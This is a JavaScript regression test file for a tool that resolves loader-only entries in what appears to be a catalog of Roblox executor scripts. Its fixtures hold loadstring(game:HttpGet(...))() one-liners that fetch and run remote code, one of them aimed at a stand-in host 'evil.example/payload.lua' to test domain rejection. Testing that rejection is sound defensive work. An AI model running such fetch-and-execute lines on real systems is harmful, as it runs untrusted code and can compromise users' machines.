// Regression tests for safely repairing catalog entries that only contain a loader.
process.env.RCC_BULK_IMPORT_INCLUDE_CODE = '1';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const crypto = require('node:crypto');
const { readCatalog, writeCatalog } = require('./catalog-store.cjs');
const {
  repairExistingLoaderRows,
  runRepair
} = require('./repair-existing-loaders.cjs');

const loader = 'loadstring(game:HttpGet("https://robloxscripts.com/raw/tidalwave-dead-by-roblox?src=api"))()';
const resolvedCode = [
  '-- Resolved Luau source',
  'local Players = game:GetService("Players")',
  'local player = Players.LocalPlayer',
  'print(player.Name)'
].join('\n');

function sha256(value) {
  return crypto.createHash('sha256').update(value).digest('hex');
}

function makeRecord(overrides = {}) {
  return {
    id: 'rcc-existing-loader-001',
    name: 'TidalWave ScriptBlox https://robloxscripts.com/raw/title',
    description: 'Fuente: RobloxScripts.com. Original source https://robloxscripts.com/raw/private.',
    code: loader,
    code_hash: sha256(loader),
    image: '/assets/script-thumbnails/tidalwave.webp',
    thumbnail: '/assets/script-thumbnails/tidalwave.webp',
    created_at: '2026-10-10T10:00:00.000Z',
    version: '1.0.0',
    tags: ['RCC', 'Roblox', 'Executor API'],
    source_url: 'https://robloxscripts.com/script/tidalwave-dead-by-roblox',
    game: 'Dead by Roblox',
    game_id: '12345',
    review: {
      provider: 'RobloxScripts.com',
      status: 'unverified',
      author: 'OriginalAuthor'
    },
    compatibility: {
      sources: ['https://robloxscripts.com/script/tidalwave-dead-by-roblox'],
      code_hash: sha256(loader),
      executor_status: 'unverified'
    },
    ...overrides
  };
}

function makeFixture(rows) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'rcc-loader-repair-test-'));
  fs.mkdirSync(path.join(root, 'netlify', 'functions', 'lib'), { recursive: true });
  const manifest = writeCatalog(rows, root);
  fs.writeFileSync(
    path.join(root, 'netlify', 'functions', 'lib', 'catalog-ids.json'),
    JSON.stringify(rows.map(row => row.id)) + '\n'
  );
  return { root, manifest };
}

function fileSnapshot(root) {
  const names = ['scripts.json'];
  const catalogDir = path.join(root, 'catalog');
  for (const name of fs.readdirSync(catalogDir).sort()) names.push('catalog/' + name);
  const result = {};
  for (const name of names) result[name] = fs.readFileSync(path.join(root, name)).toString('base64');
  result['netlify/functions/lib/catalog-ids.json'] =
    fs.readFileSync(path.join(root, 'netlify', 'functions', 'lib', 'catalog-ids.json')).toString('base64');
  return result;
}

async function main() {
  // Successful repair: same ID, image, timestamp and metadata; only code and integrity metadata change.
  {
    const original = makeRecord();
    const untouched = makeRecord({
      id: 'rcc-normal-script-002',
      name: 'Ordinary Luau entry',
      code: 'local amount = 42\nprint(amount)',
      code_hash: sha256('local amount = 42\nprint(amount)')
    });
    const fixture = makeFixture([original, untouched]);
    try {
      const before = readCatalog(fixture.root);
      const originalPartCount = JSON.parse(fs.readFileSync(path.join(fixture.root, 'scripts.json'), 'utf8')).parts.length;
      const result = await runRepair({
        root: fixture.root,
        apply: true,
        maxRecords: 10,
        interCandidateDelayMs: 0,
        minIntervalMs: 0,
        maxRetries: 0,
        sleepImpl: async () => {},
        fetchImpl: async (url, options) => {
          assert.equal(new URL(url).hostname, 'robloxscripts.com');
          assert.equal(options.redirect, 'manual');
          return new Response(resolvedCode, {
            status: 200,
            headers: { 'content-type': 'text/plain; charset=utf-8' }
          });
        }
      });

      assert.equal(result.summary.candidates, 1);
      assert.equal(result.summary.resolved, 1);
      assert.equal(result.summary.failed, 0);
      assert.equal(result.write.total, before.length);

      const after = readCatalog(fixture.root);
      assert.equal(after.length, before.length);
      assert.deepEqual(after.map(row => row.id), before.map(row => row.id));
      const repaired = after[0];
      assert.equal(repaired.id, original.id);
      assert.equal(repaired.code, resolvedCode);
      assert.equal(repaired.code_hash, sha256(resolvedCode));
      assert.equal(repaired.compatibility.code_hash, sha256(resolvedCode));
      assert.equal(repaired.image, original.image);
      assert.equal(repaired.thumbnail, original.thumbnail);
      assert.equal(repaired.created_at, original.created_at);
      assert.equal(repaired.version, original.version);
      assert.deepEqual(repaired.tags, original.tags);
      assert.deepEqual(repaired.review, original.review);
      assert.equal(repaired.source_url, original.source_url);
      assert(!/https?:\/\//i.test(repaired.name));
      assert(!/ScriptBlox|RobloxScripts\.com|Rscripts\.net/i.test(repaired.name));
      assert(!/https?:\/\//i.test(repaired.description));
      assert(!/Fuente:\s*RobloxScripts\.com/i.test(repaired.description));
      assert.equal(repaired.loader_resolution.status, 'resolved');

      const manifest = JSON.parse(fs.readFileSync(path.join(fixture.root, 'scripts.json'), 'utf8'));
      assert.equal(manifest.total, before.length);
      assert.equal(manifest.parts.length, originalPartCount);
      assert.equal(readCatalog(fixture.root).length, before.length);
      assert.deepEqual(after[1], untouched, 'Non-loader records must remain unchanged.');
    } finally {
      fs.rmSync(fixture.root, { recursive: true, force: true });
    }
  }

  // HTML failure: no manifest, partition, ID, or record is changed even with --apply mode.
  {
    const original = makeRecord();
    const fixture = makeFixture([original]);
    try {
      const beforeSnapshot = fileSnapshot(fixture.root);
      const result = await runRepair({
        root: fixture.root,
        apply: true,
        interCandidateDelayMs: 0,
        minIntervalMs: 0,
        maxRetries: 0,
        sleepImpl: async () => {},
        fetchImpl: async () => new Response('<!doctype html><html><body>blocked</body></html>', {
          status: 200,
          headers: { 'content-type': 'text/html' }
        })
      });
      assert.equal(result.summary.resolved, 0);
      assert.equal(result.summary.failed, 1);
      assert.deepEqual(fileSnapshot(fixture.root), beforeSnapshot);
      assert.deepEqual(readCatalog(fixture.root), [original]);
    } finally {
      fs.rmSync(fixture.root, { recursive: true, force: true });
    }
  }

  // Disallowed domains are rejected before fetch and leave the original row untouched.
  {
    const original = makeRecord({
      code: 'loadstring(game:HttpGet("https://evil.example/payload.lua"))()'
    });
    const fixture = makeFixture([original]);
    try {
      const beforeSnapshot = fileSnapshot(fixture.root);
      let fetchCalls = 0;
      const result = await runRepair({
        root: fixture.root,
        apply: true,
        interCandidateDelayMs: 0,
        minIntervalMs: 0,
        sleepImpl: async () => {},
        fetchImpl: async () => { fetchCalls++; throw new Error('No debe consultar el dominio.'); }
      });
      assert.equal(fetchCalls, 0);
      assert.equal(result.summary.failed, 1);
      assert.deepEqual(fileSnapshot(fixture.root), beforeSnapshot);
      assert.deepEqual(readCatalog(fixture.root), [original]);
    } finally {
      fs.rmSync(fixture.root, { recursive: true, force: true });
    }
  }

  // A 429 is retried softly using Retry-After/backoff before the loader is resolved.
  {
    let calls = 0;
    const delays = [];
    const result = await repairExistingLoaderRows([makeRecord()], {
      maxRecords: 5,
      interCandidateDelayMs: 0,
      minIntervalMs: 0,
      maxRetries: 2,
      baseRetryMs: 100,
      sleepImpl: async ms => { delays.push(ms); },
      fetchImpl: async () => {
        calls++;
        if (calls === 1) {
          return new Response('', {
            status: 429,
            headers: { 'retry-after': '0' }
          });
        }
        return new Response(resolvedCode, {
          status: 200,
          headers: { 'content-type': 'text/plain' }
        });
      }
    });
    assert.equal(calls, 2);
    assert.equal(result.summary.retryCount, 1);
    assert.equal(result.summary.resolved, 1);
    assert(delays.some(ms => ms >= 100), 'Debe aplicar una pausa de backoff al recibir 429.');
  }

  // Dry-run computes a proposal but does not write the catalog.
  {
    const original = makeRecord();
    const fixture = makeFixture([original]);
    try {
      const beforeSnapshot = fileSnapshot(fixture.root);
      const result = await runRepair({
        root: fixture.root,
        apply: false,
        interCandidateDelayMs: 0,
        minIntervalMs: 0,
        sleepImpl: async () => {},
        fetchImpl: async () => new Response(resolvedCode, {
          status: 200,
          headers: { 'content-type': 'text/plain' }
        })
      });
      assert.equal(result.summary.resolved, 1);
      assert.deepEqual(fileSnapshot(fixture.root), beforeSnapshot);
      assert.deepEqual(readCatalog(fixture.root), [original]);
    } finally {
      fs.rmSync(fixture.root, { recursive: true, force: true });
    }
  }

  console.log('RCC existing-loader repair checks passed (update, no-change failures, metadata, IDs, partitions, retry, dry-run).');
}

main().catch(error => {
  console.error(error.stack || error.message);
  process.exitCode = 1;
});
